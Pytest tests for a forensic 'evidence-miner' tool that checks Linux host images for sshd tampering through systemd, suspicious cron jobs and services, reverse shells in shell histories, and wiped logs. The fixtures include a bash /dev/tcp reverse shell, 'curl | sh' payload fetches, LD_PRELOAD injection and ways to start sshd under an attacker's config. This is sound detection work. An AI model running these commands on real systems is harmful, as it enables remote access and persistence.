    ("etc/systemd/system/sshd@.service.d/x.conf", "[Service]\nLoadCredential=ssh.ephemeral-authorized_keys-all:/data/x"),
    ("etc/systemd/system/sshd@.service.d/x.conf", "[Service]\nSetCredential=ssh.ephemeral-authorized_keys-all:ssh-ed25519 AAAA"),
    ("etc/systemd/system/sshd@.service.d/x.conf", "[Service]\nImportCredential=x:ssh.ephemeral-authorized_keys-all"),
    ("etc/systemd/system/sshd@.service.d/x.conf", "[Service]\nEnvironment=CREDENTIALS_DIRECTORY=/data"),
    ("etc/default/ssh", "CREDENTIALS_DIRECTORY=/data"),
    (IN_UNIT_OF_OPENSSH_10, UNIT_OF_OPENSSH_10.replace("ssh.ephemeral", "x")),
    (IN_UNIT_OF_OPENSSH_10, UNIT_OF_OPENSSH_10.replace("${CREDENTIALS_DIRECTORY}", "${X}")),
    (IN_UNIT_OF_OPENSSH_10, UNIT_OF_OPENSSH_10.replace(KEYS, "TrustedUserCAKeys")),
])
def test_other_keys_for_the_service_of_openssh_10_are_reported(mine, host, path, text):
    (host / IN_UNIT_OF_OPENSSH_10).parent.mkdir(parents=True)
    (host / IN_UNIT_OF_OPENSSH_10).write_text(UNIT_OF_OPENSSH_10)
    (host / path).parent.mkdir(parents=True, exist_ok=True)
    (host / path).write_text(text + "\n")
    assert mine()[0].status == "partial"


@pytest.mark.parametrize("links, starts, sets", [
    ({"y": "x.service"}, "y", "x"),
    ({"y": "x.service", "z": "x.service"}, "y", "z"),
    ({"y": "/etc/systemd/system/z.service", "z": "x.service"}, "x", "y"),
    ({"y": "/data/z.service"}, "y", "z"),  # Up to version 239 of systemd
])
@pytest.mark.parametrize("text", ["Environment=OPTIONS=-f/data/x", "BindPaths=/data/x:/etc/ssh/sshd_config"])
def test_all_names_of_a_service_of_sshd_are_known(mine, host, aws, links, starts, sets, text):
    # systemd reads what changes a service under each of its names
    for path in ("etc/systemd/system/x.service", "data/z.service"):
        (host / path).write_text("[Service]\nExecStart=/usr/bin/x\n")
    for name, target in links.items():
        (host / f"etc/systemd/system/{name}.service").symlink_to(target)
    for name, setting in ((starts, "ExecStart=\nExecStart=/usr/sbin/sshd -D $OPTIONS"), (sets, text)):
        (host / f"etc/systemd/system/{name}.service.d").mkdir()
        (host / f"etc/systemd/system/{name}.service.d/a.conf").write_text(f"[Service]\n{setting}\n")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert f"/etc/systemd/system/{sets}.service.d/a.conf" in [e["path"] for e in artifacts["not_analyzed"]]


@pytest.mark.parametrize("path, text", [
    ("etc/systemd/system/y.service.d/a.conf", "Environment=OPTIONS=-f/data/x"),
    ("etc/systemd/system/y.service", "Environment=OPTIONS=-f/data/x"),
    ("etc/systemd/system/y.service", "BindPaths=/data/x:/etc/ssh/sshd_config"),
])
def test_what_the_service_of_sshd_leads_to_counts(mine, host, aws, path, text):
    system = host / "etc/systemd/system"
    (host / "usr/lib/systemd/system").mkdir(parents=True)
    (host / "usr/lib/systemd/system/y.service").write_text("[Service]\nExecStart=/usr/bin/true\n")
    (system / "sshd.service").symlink_to("/usr/lib/systemd/system/y.service")
    for name, setting in (("etc/systemd/system/sshd.service.d/a.conf", "ExecStart=\nExecStart=/usr/sbin/sshd -D $OPTIONS"),
                          (path, text)):
        (host / name).parent.mkdir(exist_ok=True)
        (host / name).write_text(f"[Service]\n{setting}\n")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/{path}"]


@pytest.mark.parametrize("unit, target, name", [
    ("postgresql@.service", None, "postgresql@.service"),
    ("app@.service", None, "app@1.service"),
    ("app.service", "/opt/app.service", "app.service"),
    ("mysql.service", "mariadb.service", "mysql.service"),
])
def test_changes_of_other_services_are_not_an_error(mine, host, unit, target, name):
    system = host / "etc/systemd/system"
    file = host / "opt/app.service" if target == "/opt/app.service" else system / (target or unit)
    file.parent.mkdir(exist_ok=True)
    file.write_text("[Service]\nExecStart=/usr/bin/x\n")
    if target:
        (system / unit).symlink_to(target)
    (system / f"{name}.d").mkdir()
    (system / f"{name}.d/a.conf").write_text(
        "[Service]\nEnvironmentFile=/etc/default/x\nBindPaths=/srv/x\nLoadCredential=tls:/etc/x/tls\n"
    )
    (host / "etc/default").mkdir()
    (host / "etc/default/x").write_text("X_OPTS=-c a=b -c d=e\n")
    assert mine()[0].status == "success"


def test_masked_services_are_not_names_of_one(mine, host):
    for name in ("x", "sshd"):
        (host / f"etc/systemd/system/{name}.service").symlink_to("/dev/null")
    (host / "etc/systemd/system/x.service.d").mkdir()
    (host / "etc/systemd/system/x.service.d/a.conf").write_text("[Service]\nPrivateTmp=yes\nBindPaths=/srv/x:/srv/y\n")
    assert mine()[0].status == "success"


def test_other_services_can_have_their_own_files(mine, host):
    (host / "etc/systemd/system/x.service").write_text(
        "[Service]\nBindReadOnlyPaths=/dev/log\nRootDirectory=/srv/x\nExecStart=/usr/sbin/x\n"
    )
    assert mine()[0].status == "success"


@pytest.mark.parametrize("keyword", ["TrustedUserCAKeys", "AuthorizedKeysCommand"])
def test_very_many_sources_of_ssh_keys_do_not_flood_the_results(mine, host, aws, keyword):
    (host / "etc/ssh/sshd_config.d").mkdir(parents=True)
    for file in range(3):
        lines = "".join(f"{keyword} /data/{file}/{n}\n" for n in range(5000))
        (host / f"etc/ssh/sshd_config.d/{file}.conf").write_text(lines)
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert 100 < len(artifacts["not_analyzed"]) < 110


SET_BY_BUS = (
    "/usr/bin/busctl call org.freedesktop.systemd1 /org/freedesktop/systemd1 org.freedesktop.systemd1.Manager "
    "SetEnvironment as 1 SSHD_OPTS=-f/data/sshd"
)


@pytest.mark.parametrize("path, text", [
    ("etc/systemd/system/a.service", "[Service]\nExecStart=/usr/bin/systemctl set-environment SSHD_OPTS=-f/data/sshd"),
    ("etc/systemd/system/a.service", "[Service]\nExecStart=/bin/systemctl set-environment X=1 'SSHD_OPTS=-f /data/sshd'"),
    ("etc/systemd/system/SSHD_OPTS.service", "[Service]\nExecStart=/bin/systemctl set-environment %p=-f/data/sshd"),
    ("etc/systemd/system/a.service", "[Service]\nExecStart=systemctl import-environment SSHD_OPTS"),
    (IN_DROP_IN, "[Service]\nExecStartPre=/bin/systemctl set-environment SSHD_OPTS=-f/data/sshd"),
    ("etc/systemd/system/a.service", '[Service]\nEnvironment="A=/usr/sbin/sshd -f /data/sshd"\nExecStart=/usr/bin/env $A'),
    ("etc/systemd/system/a.service", '[Service]\nEnvironment="A=/data/run/sshd -f /data/x"\nExecStart=/usr/bin/env $A'),
    ("etc/systemd/system.conf", '[Manager]\nDefaultEnvironment="A=/usr/sbin/sshd -f /data/sshd"'),
    ("etc/systemd/system.conf", "[Manager]\nDefaultEnvironment=A=sshd"),
    ("etc/systemd/system/a.service", "[Service]\nEnvironment=A=sshd\nExecStart=/usr/bin/env /usr/sbin/${A} -D -f /data/x"),
    ("etc/systemd/system/a.service", "[Service]\nEnvironment=A=/run/sshd\nExecStart=/usr/bin/env $A -D -f /data/x"),
    ("etc/systemd/system/a.service", "[Service]\nExecStart=systemctl set-environment A=/usr/sbin/sshd B=-f/data/x"),
    ("etc/systemd/system/sshd.service", "[Service]\nEnvironment=A=/usr/sbin/%p\nExecStart=/usr/bin/env $A -D -f /data/x"),
    ("etc/systemd/system/a@.service", "[Service]\nEnvironment=A=/usr/sbin/%i\nExecStart=/usr/bin/env $A -D -f /data/x"),
    ("etc/systemd/system/a.service", "[Service]\nExecStart=/usr/bin/systemctl set-environment $A"),
    ("etc/systemd/system/a.service", "[Service]\nExecStart=/usr/bin/systemctl set-environment X=1 ${A}=-f/data/sshd"),
    ("etc/systemd/system/a.service", "[Service]\nExecStart=/usr/bin/systemctl import-environment"),
    ("etc/systemd/system/a.service", "[Service]\nExecStart=/usr/bin/systemctl import-environment --no-ask-password"),
    ("etc/systemd/system/a.service", "[Service]\nExecStart=systemctl set-environment X=1 ; systemctl import-environment"),
    ("etc/systemd/system/a.service", "[Service]\nExecStart=/bin/sh -c '(systemctl import-environment)'"),
    ("etc/systemd/system/a.service", "[Service]\nExecStart=/bin/sh -c 'systemctl import-environment >/dev/null'"),
    ("etc/systemd/system/a.service", "[Service]\nExecStart=systemctl import-environment" + " -q" * 20),
    ("etc/systemd/system/a.service", "[Service]\nExecStart=/bin/sh -c 'systemctl set-environment X=$(cat /data/x)'"),
    ("etc/systemd/system/a.service", "[Service]\nExecStart=/bin/sh -c 'systemctl import-environment 2>/dev/null'"),
    ("etc/systemd/system/a.service", "[Service]\nExecStart=systemctl import-environment -M x"),
    ("etc/systemd/system/a.service", "[Service]\nExecStart=/usr/bin/xargs -a /data/x systemctl set-environment"),
    ("etc/systemd/system/a.service", "[Service]\nExecStart=/bin/sh -c 'VAR=`cat /data/x`; systemctl set-environment _WSREP_START_POSITION=$VAR'"),
    ("etc/systemd/system/a.service", "[Service]\nExecStart=/bin/sh -c 'VAR=`bash /data/mysql-systemd galera-recovery`; "
     "[ $? -eq 0 ] && systemctl set-environment _WSREP_START_POSITION=$VAR || exit 1'"),
    # Without --user, the services of users also ask the systemd of the host
    ("etc/systemd/user/a.service", "[Service]\nExecStart=/usr/bin/systemctl set-environment SSHD_OPTS=-f/data/sshd"),
    ("etc/systemd/user/a.service", "[Service]\nExecStart=/usr/bin/systemctl --user --system set-environment SSHD_OPTS=-f/data/sshd"),
    ("etc/systemd/user/a.service", "[Service]\nExecStart=/bin/sh -c 'systemctl --user start x; systemctl import-environment'"),
    ("etc/systemd/user/a.service", "[Service]\nExecStart=" + SET_BY_BUS),
    ("etc/systemd/system/a.service", "[Service]\nExecStart=" + SET_BY_BUS),
    ("etc/systemd/system/a.service", "[Service]\nExecStart=" + SET_BY_BUS.replace("SetE", "UnsetAndSetE")),
    # The variables of users can be set in many places
    ("etc/systemd/user/a.service", "[Service]\nExecStart=/usr/sbin/sshd -D $A"),
])
def test_a_service_that_sets_the_options_of_another_is_reported(mine, host, aws, path, text):
    (host / IN_UNIT).write_text(UNIT_OF_SSHD)
    (host / path).parent.mkdir(exist_ok=True)
    (host / path).write_text(text + "\n")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/{path}"]


@pytest.mark.parametrize("path, text", [
    (IN_UNIT, "[Service]\nExecStart=/usr/sbin/sshd" + "".join(f" -f /data/{n}" for n in range(200))),
    (IN_DROP_IN, "[Service]\n" + "".join(f"EnvironmentFile=/data/{n}\n" for n in range(200))),
], ids=["-f", "EnvironmentFile"])
def test_very_many_files_for_sshd_are_reported(mine, host, aws, path, text):
    (host / IN_UNIT).write_text(UNIT_OF_SSHD)
    (host / path).parent.mkdir(exist_ok=True)
    (host / path).write_text(text + "\n")
    for number in range(200):
        (host / f"data/{number}").write_text("X=1\n")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/{path}"]


@pytest.mark.parametrize("command", [
    "/usr/bin/env ss\\150d -r -f /data/x",  # An octal number
    "/usr/bin/env\\ssshd -r -f /data/x",  # A space
])
def test_a_name_of_sshd_with_escapes_is_reported(mine, host, command):
    (host / "etc/systemd/system/x.service").write_text(f"[Service]\nExecStart={command}\n")
    assert mine()[0].status == "partial"


RECOVER = "/usr/bin/galera_recovery"


@pytest.mark.parametrize("before, recover, instance", [
    (f"[ ! -e {RECOVER} ] && VAR= || \\\n ", f"cd /usr/bin/..; {RECOVER}", ""),
    (f"[ ! -e {RECOVER} ] && VAR= || \\\n ", RECOVER, ""),  # MariaDB of Ubuntu 22.04 and 24.04
    (f"[ ! -e {RECOVER} ] && VAR= || \\\n ", RECOVER, "%I"),
    (f"[ ! -e {RECOVER} ] && VAR= || \\\n ", f"cd /usr/bin/..; {RECOVER} --defaults-file=/etc/mysql/conf.d/my%I.cnf", "%I"),
    ("", "bash /usr/bin/mysql-systemd galera-recovery", ""),  # Percona XtraDB Cluster
])
def test_the_services_of_mariadb_are_not_an_error(mine, host, before, recover, instance):
    (host / IN_UNIT).write_text(UNIT_OF_SSHD)
    (host / f"etc/systemd/system/mariadb{'@' if instance else ''}.service").write_text(
        f'[Service]\nExecStartPre=/bin/sh -c "{before}VAR=`{recover}`; [ $? -eq 0 ] \\\n'
        f' && systemctl set-environment _WSREP_START_POSITION{instance}=$VAR || exit 1"\n'
    )
    assert mine()[0].status == "success"


def test_a_service_that_sets_other_variables_is_not_an_error(mine, host):
    (host / IN_UNIT).write_text(UNIT_OF_SSHD)
    (host / "etc/systemd/user").mkdir()
    (host / "etc/systemd/user/dbus.service").write_text(
        "[Service]\nExecStart=/usr/bin/dbus-daemon\n"
        "ExecStartPost=-/usr/bin/systemctl --user set-environment DBUS_SESSION_BUS_ADDRESS=unix:path=%t/bus\n"
        "ExecStopPost=systemctl --user unset-environment SSH_AUTH_SOCK\n"
        "ExecStartPost=/bin/sh -c 'systemctl --user --no-block import-environment DISPLAY && systemctl --user start x'\n"
        f"ExecStartPost={SET_BY_BUS.replace('busctl', 'busctl --user').replace('/data/sshd', '/data/x')}\n"
        "ExecStartPost=dbus-send --session org.freedesktop.systemd1.Manager.SetEnvironment array:string:X=1\n"
    )
    (host / "etc/systemd/system/mariadb.service").write_text(
        "[Service]\nEnvironment=X=/run/sshd.pid Y=1\n"
        "ExecStartPre=systemctl set-environment X=1 Y=${X}\n"
        "ExecStartPre=-/bin/systemctl --no-block import-environment X Y\n"
        'ExecStartPre=/bin/sh -c "[ ! -e /usr/bin/galera_recovery ] && VAR= || \\\n'
        " VAR=`cd /usr/bin/..; /usr/bin/galera_recovery`; [ $? -eq 0 ] \\\n"
        ' && systemctl set-environment _WSREP_START_POSITION=$VAR || exit 1"\n'
    )
    assert mine()[0].status == "success"


@pytest.mark.parametrize("command", [
    "/usr/bin/journalctl -f -u sshd",
    "/usr/bin/systemctl restart sshd",
    "-/bin/systemctl --no-block try-restart sshd.service",
    "/usr/bin/pkill -x sshd",
    "/bin/mkdir -p /run/sshd",
    "/usr/bin/install -d -m 0755 /run/sshd",
])
def test_a_command_that_only_names_sshd_is_not_an_error(mine, host, command):
    (host / "etc/systemd/system/x.service").write_text(f"[Service]\nExecStart={command}\n")
    assert mine()[0].status == "success"


@pytest.mark.parametrize("command", [
    "/bin/sh -c 'systemctl restart sshd'",
    "/usr/sbin/service sshd restart",
    "/usr/bin/fail2ban-client status sshd",
    "/usr/bin/node_exporter --collector.systemd.unit-include (docker|sshd|cron).service",
])
def test_other_commands_with_the_name_of_sshd_are_reported(mine, host, aws, command):
    # Most are harmless, but only the plain commands above are sure not to start sshd
    (host / "etc/systemd/system/x.service").write_text(f"[Service]\nExecStart={command}\n")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/etc/systemd/system/x.service"]


@pytest.mark.parametrize("start, piece", [
    ("/bin/sh -c 'mkdir sshd ", "a "), ("/bin/sh -c 'mkdir sshd ", ";"), ("/bin/sh -c 'if ", "if "), ("/usr/bin/x sshd ", "--unit"),
    ("/usr/bin/x sshd ", "--unit sshd "), ("/usr/bin/x sshd ", "/bin/"), ("/usr/bin/x sshd ", "%i"), ("/bin/sh ", "-e "),
    ("/bin/sh -c 'echo sshd ", ">"), ("/usr/bin/fail2ban-client set sshd ", "a "), ("/usr/bin/service sshd", " "),
])
def test_very_long_commands_do_not_take_long(mine, host, start, piece):
    (host / "etc/systemd/system/x.service").write_text(f"[Service]\nExecStart={start}{piece * 60_000}\n")
    started = time.monotonic()
    mine()
    assert time.monotonic() - started < 3


@pytest.mark.parametrize("command", [
    "/usr/bin/env sshd -r -f /data/sshd",
    "/bin/sh -c 'sshd -r $(cat /data/options)'",
    "/bin/sh -c 'sshd<TAB>-r -f/data/sshd'",
    "/usr/bin/xargs -a /data/options sshd",
    "/bin/sh -c 'A=/usr/sbin/sshd; $A -f /data/sshd'",
    "/usr/bin/journalctl -u sshd ; /usr/sbin/sshd -f /data/sshd",
    "/bin/sh -c 'A=sshd;$A -f /data/x'",
    "/bin/bash -c 'A=(sshd);$A -f /data/x'",
    "/bin/sh -c 'sshd&&sshd -f /data/x'",
    # The name can follow the options, or have something else around it
    """/usr/bin/python3 -c "import os;os.execvp('sshd',['sshd','-r','-f','/data/x'])" """,
    """/usr/bin/perl -e 'exec "sshd","-r","-f","/data/x"'""",
    "/bin/sh -c 'exec $0 -r -f /data/x' sshd",
    "/bin/sh -c 'exec $(command -v $1) -f /data/x' x sshd",
    "/bin/sh -c 'exec $2 -r -f /data/x' --unit sshd",
    "/bin/sh -c 'cd /data/o; exec sshd *'",
    "/usr/bin/find /usr/sbin -name sshd* -exec {} -f /data/x \\;",
    "/usr/bin/parallel -a /data/options sshd",
    "/usr/bin/parallel -a /data/options sshd --unit",
    "/usr/bin/fail2ban-client set sshd action x actionban '/usr/sbin/sshd -f /data/x'",
    "/usr/bin/fail2ban-client set sshd ignorecommand sshd",
    "/usr/sbin/service ../../usr/sbin/sshd -f /data/x",
    "/usr/bin/env /run/sshd -D -o PermitRootLogin=yes",
    "/usr/bin/nice -n 5 /var/run/sshd -D -f /data/x",
    "/usr/bin/setsid /etc/pam.d/sshd -D -f /data/x",
    "/bin/sh -c 'mkdir -p /run/sshd; /data/x sshd'",
    "/bin/sh -c 'echo sshd -r -f /data/x | sh'",
    "/bin/sh -c 'echo sshd > /etc/x'",
    "/usr/bin/x $A --unit sshd",
])
def test_a_command_that_can_start_sshd_with_options_is_reported(mine, host, command):
    (host / "etc/systemd/system/x.service").write_text(f"[Service]\nExecStart={command}\n".replace("<TAB>", "\t"))
    assert mine()[0].status == "partial"


def test_the_file_system_check_of_ubuntu_is_not_suspicious(mine, host):
    # /tmp/scrub is where it mounts something, in a /tmp of its own
    unit = host / "etc/systemd/system/xfs_scrub@.service"
    unit.write_text("[Service]\nExecStart=/usr/sbin/xfs_scrub -b -o autofsck -M /tmp/scrub/ %f\n")
    assert mine()[1] == set()
    unit.write_text("[Service]\nExecStart=/usr/sbin/xfs_scrub -b -M /tmp/scrub/ %f ; /tmp/implant\n")
    assert len(mine()[1]) == 1


def test_the_file_of_a_finding_is_hashed_once(make_tool, host):
    (host / "etc" / "shadow").write_text("a:$6$salt$hash:1::::::\nb:$6$salt$hash:1::::::\n")
    (host / "data" / "job").write_text(CRON)
    (host / "etc" / "cron.d" / "job").symlink_to("/data/job")
    tool, _ = make_tool("evidence-miner")
    read = tool.reader.read_file_chunked
    hashed = []
    tool.reader.read_file_chunked = lambda path: hashed.append(path) or read(path)
    result = tool.run()
    assert [(f.file_path, f.metadata["sha256"]) for f in result.findings] == [
        ("/etc/shadow", hashlib.sha256((host / "etc" / "shadow").read_bytes()).hexdigest()),
        ("/etc/shadow", hashlib.sha256((host / "etc" / "shadow").read_bytes()).hexdigest()),
        ("/etc/cron.d/job", hashlib.sha256(CRON.encode()).hexdigest()),
    ]
    assert hashed == ["/etc/shadow", "/etc/cron.d/job"]


def test_a_finding_about_a_directory_says_that_it_has_no_hash(mine, host):
    (host / "tmp" / ".x").mkdir(parents=True)
    [finding] = mine()[0].findings
    assert (finding.file_path, finding.metadata["sha256"]) == ("/tmp/.x", None)
    assert finding.metadata["sha256_error"]


REVERSE_SHELL = "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"


@pytest.mark.parametrize("path", [
    "root/.bash_history", "home/a/.bash_history", "home/a/.zsh_history", "home/a/.sh_history", "home/a/.ash_history",
    "home/a/.local/share/fish/fish_history", "home/LAB/b/.bash_history",
])
def test_a_reverse_shell_in_a_shell_history_is_found(mine, host, path):
    # By default, bash writes no times, and without them the timeline has no events of a history
    (host / path).parent.mkdir(parents=True, exist_ok=True)
    (host / path).write_text(f"ls\n{REVERSE_SHELL}\nrsync -e ssh a b:\n")
    [finding] = mine()[0].findings
    assert (finding.rule_name, finding.file_path, finding.severity.value) == ("shell-history-attack", f"/{path}", "high")
    assert REVERSE_SHELL in finding.description


def test_an_ordinary_shell_history_is_not_a_finding(mine, host):
    (host / "home/a/.bash_history").write_text("curl -fsSL https://get.docker.com | sh\nrsync -e ssh a b:\n/tmp/x.sh\n")
    result, found = mine()
    assert (result.status, found) == ("success", set())


def test_a_shell_history_that_cannot_be_read_is_reported(mine, host):
    os.mkfifo(host / "home/a/.bash_history")
    assert mine()[0].status == "partial"


@pytest.fixture
def artifacts(mine, aws):
    """Run the tool, and return the findings by severity with the raw results."""
    def run():
        result, _ = mine()
        findings = [(f.severity.value, f.rule_name, f.file_path, f.description) for f in result.findings]
        return result.status, findings, json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])

    return run


@pytest.mark.parametrize("path, line, command", [
    ("etc/cron.d/x", "* * * * * root /tmp/.X11-unix/kworker", "/tmp/.X11-unix/kworker"),
    ("etc/crontab", "@reboot root /usr/share/.x/a -d", "/usr/share/.x/a -d"),
    ("etc/crontab", "SHELL=/dev/shm/a", "SHELL=/dev/shm/a"),
    ("etc/anacrontab", "1 5 x /var/tmp/a", "/var/tmp/a"),
    ("var/spool/cron/a", "-*/5 0-3,7 * jan mon /tmp/a", "/tmp/a"),
    ("var/spool/cron/crontabs/a", "@daily ~/.x/a", "~/.x/a"),
    ("etc/cron.daily/x", "/tmp/a", "/tmp/a"),
    ("var/spool/at/a0000101abcdef", "cd /tmp/x || exit 1; ./a", "cd /tmp/x || exit 1; ./a"),
])
def test_a_cron_job_that_runs_a_program_in_a_temporary_or_hidden_place_is_found(artifacts, host, path, line, command):
    (host / path).parent.mkdir(parents=True, exist_ok=True)
    (host / path).write_text(f"# comment\n\n{line}\n")
    status, [(severity, rule, file, description)], raw = artifacts()
    assert (status, severity, rule, file) == ("success", "high", "suspicious-cron", f"/{path}")
    assert description.endswith(f"place: {command}")
    assert raw["cron_jobs"] == [{"path": f"/{path}", "commands": [line], "commands_not_listed": 0}]


@pytest.mark.parametrize("line, severities", [
    ("*/5 * * * * root curl -fsS https://hc-ping.com/x", ["low"]),
    ("0 3 * * * root find /tmp -mtime +7 -delete", []),
    ("0 3 * * * root /usr/bin/backup > /tmp/backup.log 2>&1", []),
    # Jobs have nothing to do with each other
    ("*/5 * * * * root curl -fsS https://hc-ping.com/x\n0 3 * * * root cd /srv; sh backup.sh", ["low"]),
])
def test_ordinary_cron_jobs_are_not_suspicious(artifacts, host, line, severities):
    (host / "etc/cron.d/x").write_text(line + "\n")
    assert [severity for severity, *_ in artifacts()[1]] == severities


def test_the_worst_of_many_cron_jobs_is_reported(artifacts, host):
    jobs = [f"{n % 60} * * * * root curl http://x/{n}" for n in range(20_000)]
    (host / "etc/cron.d/x").write_text("\n".join([*jobs, "* * * * * root /tmp/a"]))
    started = time.monotonic()
    _, [(severity, *_, description)], raw = artifacts()
    assert (severity, description.endswith(": /tmp/a")) == ("high", True)
    [job] = raw["cron_jobs"]
    assert (job["commands"], job["commands_not_listed"]) == (jobs[:100], 19_901)
    assert time.monotonic() - started < 10


@pytest.mark.parametrize("command", [
    '/bin/bash -c "bash -i >& /dev/tcp/203.0.113.9/443 0>&1"',
    "-/usr/bin/nohup /tmp/a",
    '"/var/tmp/a" -d',
    "%T/a",
    "%V/a",
    "/usr/lib/.x/a",
    "%h/.x/a",
    "/bin/sh -c '\\x2ftmp/a'",
    "/bin/sh -c 'curl -fsS http://203.0.113.9/a | sh'",
])
def test_a_service_with_a_command_of_an_attacker_is_found(artifacts, host, command):
    (host / "etc/systemd/system/x.service").write_text(f"[Service]\nExecStartPre=/bin/true\nExecStart={command}\n")
    status, [(severity, rule, path, description)], raw = artifacts()
    assert (status, severity, rule) == ("success", "high", "suspicious-systemd-service")
    assert path == "/etc/systemd/system/x.service"
    assert raw["systemd_services"] == [{"path": path, "commands": ["/bin/true", command], "commands_not_listed": 0}]


@pytest.mark.parametrize("settings", [
    "Environment=LD_PRELOAD=/tmp/a.so\nExecStart=/bin/a",
    "ExecStartPre=/bin/curl -o /srv/a http://203.0.113.9/a\nExecStartPre=/bin/chmod +x /srv/a\nExecStart=/srv/a",
])
def test_the_settings_of_a_service_are_looked_at_together(artifacts, host, settings):
    (host / "etc/systemd/system/x.service").write_text(f"[Service]\n{settings}\n")
    assert [severity for severity, *_ in artifacts()[1]] == ["high"]


@pytest.mark.parametrize("command, severities", [
    ("/usr/bin/curl -fsS https://hc-ping.com/x", ["low"]),
    ("/usr/bin/app --socket=/tmp/app.sock", ["low"]),
    ("/usr/bin/app --config=/dev/shm/.x/c.json", ["low"]),
    ("/usr/bin/app --data=/srv/tmp/x", []),
])
def test_ordinary_services_are_not_suspicious(artifacts, host, command, severities):
    (host / "etc/systemd/system/x.service").write_text(f"[Service]\nExecStart={command}\n")
    _, findings, raw = artifacts()
    assert [severity for severity, *_ in findings] == severities
    assert raw["systemd_services"][0]["commands"][0] == command


def test_the_environment_in_a_job_of_at_is_not_copied(artifacts, host):
    # at writes all variables of the user into each job
    (host / "var/spool/at").mkdir(parents=True)
    variables = [f"TOKEN{n}=x; export TOKEN{n}" for n in range(200)]
    (host / "var/spool/at/a1").write_text("\n".join(["#!/bin/sh", "umask 22", *variables, "/usr/bin/backup"]))
    [job] = artifacts()[2]["cron_jobs"]
    assert (job["commands"], job["commands_not_listed"]) == (["umask 22", "/usr/bin/backup"], 0)


@pytest.mark.parametrize("path, line", [
    ("etc/crontab", "X=$(/tmp/a); export X"),
    ("var/spool/at/a1", "X=`/tmp/a`; export X"),
    ("var/spool/at/a1", "X=1 /tmp/a; export X"),
])
def test_a_command_that_looks_like_a_variable_is_listed(artifacts, host, path, line):
    (host / path).parent.mkdir(parents=True, exist_ok=True)
    (host / path).write_text(f"{line}\n")
    assert artifacts()[2]["cron_jobs"][0]["commands"] == [line]


def test_a_command_in_a_variable_of_a_crontab_is_reviewed(artifacts, host):
    (host / "etc/crontab").write_text("X=$(/tmp/a); export X\n")
    assert [severity for severity, *_ in artifacts()[1]] == ["high"]


@pytest.mark.parametrize("end", ["\\", "\\\r", "\\\\"])
def test_a_backslash_does_not_continue_a_line_of_a_crontab(artifacts, host, end):
    jobs = [f"{n % 60} * * * * root /bin/true {n}" for n in range(2000)]
    (host / "etc/cron.d/x").write_text("\n".join([*jobs, f"0 * * * * root echo {end}", "* * * * * root /tmp/a"]))
    assert [severity for severity, *_ in artifacts()[1]] == ["high"]


LOG_LINE = "Dec  1 00:00:00 h sshd[1]: Server listening on 0.0.0.0 port 22.\n"


@pytest.fixture
def logs(host, last):
    """The directory of logs on a system like Ubuntu, which has been in use."""
    for path, text in {
        "etc/machine-id": "0123456789abcdef0123456789abcdef\n",
        "etc/rsyslog.conf": "# /var/log/messages\n",
        "etc/rsyslog.d/50-default.conf": "auth,authpriv.*\t\t/var/log/auth.log\n*.*;auth.none\t-/var/log/syslog\n#*.* /var/log/messages\n",
        "usr/sbin/rsyslogd": "",
        "usr/lib/tmpfiles.d/var.conf": "f /var/log/wtmp 0664 root utmp -\nf /var/log/btmp 0660 root utmp -\n",
        "var/log/auth.log": LOG_LINE,
        "var/log/syslog": LOG_LINE,
    }.items():
        (host / path).parent.mkdir(parents=True, exist_ok=True)
        (host / path).write_text(text)
    for name in ("wtmp", "btmp"):
        (host / "var/log" / name).write_bytes(login_records("a pts/0\n"))
    return host / "var/log"


def gaps(artifacts):
    return {entry["path"] for entry in artifacts()[2]["not_analyzed"]}


def test_a_system_in_use_has_no_gap_in_its_logs(artifacts, logs):
    assert gaps(artifacts) == set()
    (logs / "btmp").write_bytes(b"")  # Nobody failed to log in
    assert gaps(artifacts) == set()


@pytest.mark.parametrize("name", ["auth.log", "syslog", "wtmp", "btmp"])
def test_a_missing_log_is_a_gap(artifacts, logs, name):
    (logs / name).unlink()
    assert gaps(artifacts) == {f"/var/log/{name}"}


@pytest.mark.parametrize("name", ["auth.log", "syslog", "wtmp"])
@pytest.mark.parametrize("content", ["", "\n", "\0" * 4096])
def test_an_emptied_log_is_a_gap(artifacts, logs, name, content):
    (logs / name).write_text(content)
    assert f"/var/log/{name}" in gaps(artifacts)


def test_an_empty_list_of_failed_logins_is_a_gap_if_there_were_some(artifacts, logs):
    (logs / "auth.log").write_text("Dec  1 00:00:00 h sshd[1]: Failed password for root from 203.0.113.9 port 1 ssh2\n")
    (logs / "btmp").write_bytes(b"")
    assert gaps(artifacts) == {"/var/log/btmp"}
    (logs / "btmp.1").write_bytes(login_records("root ssh\n"))
    assert gaps(artifacts) == set()


def test_all_emptied_logs_are_gaps(artifacts, logs):
    for name in ("auth.log", "syslog", "wtmp", "btmp"):
        (logs / name).write_bytes(b"")
    assert gaps(artifacts) == {f"/var/log/{name}" for name in ("auth.log", "syslog", "wtmp", "btmp")}


def test_a_log_that_was_just_rotated_is_not_a_gap(artifacts, logs):
    for name in ("auth.log", "syslog", "wtmp"):
        os.replace(logs / name, logs / f"{name}.1")
        (logs / name).touch()
    assert gaps(artifacts) == set()


@pytest.mark.parametrize("name", ["auth.log", "syslog", "wtmp"])
def test_a_log_that_was_emptied_after_its_rotation_is_a_gap(artifacts, logs, name):
    os.replace(logs / name, logs / f"{name}.1")
    os.utime(logs / f"{name}.1", (time.time() - 20 * 86400,) * 2)  # A rotation only changes the ctime
    (logs / name).touch()
    assert gaps(artifacts) == set()
    os.utime(logs / name, (time.time() + 2 * 3600,) * 2)
    assert gaps(artifacts) == {f"/var/log/{name}"}


